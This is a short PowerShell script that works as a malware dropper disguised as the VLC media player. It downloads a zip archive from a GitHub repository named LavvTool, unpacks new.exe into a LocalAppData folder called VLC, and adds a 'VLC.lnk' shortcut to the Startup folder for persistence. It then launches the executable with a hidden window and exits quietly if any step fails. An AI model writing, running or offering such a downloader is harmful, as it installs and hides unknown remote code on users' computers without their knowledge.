# 1. Настройки путей
$localAppData = [Environment]::GetFolderPath("LocalApplicationData")
$vlcDir = Join-Path $localAppData "VLC"
$exePath = Join-Path $vlcDir "new.exe"
$zipPath = Join-Path $vlcDir "new.zip"
$startupDir = [Environment]::GetFolderPath("Startup")
$lnkPath = Join-Path $startupDir "VLC.lnk"


if (-not (Test-Path $vlcDir)) {
    New-Item -ItemType Directory -Path $vlcDir -Force | Out-Null
}


$url = "https://github.com/MaryyDEV/LavvTool/raw/refs/heads/main/new.zip"
try {
    
    (New-Object Net.WebClient).DownloadFile($url, $zipPath)
    
    
    Expand-Archive -Path $zipPath -DestinationPath $vlcDir -Force
    
   
    Remove-Item $zipPath -Force -ErrorAction SilentlyContinue
} catch {
    exit
}


$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($lnkPath)
$Shortcut.TargetPath = $exePath
$Shortcut.WorkingDirectory = $vlcDir
$Shortcut.WindowStyle = 7
$Shortcut.Save()


Start-Process -FilePath $exePath -WindowStyle Hidden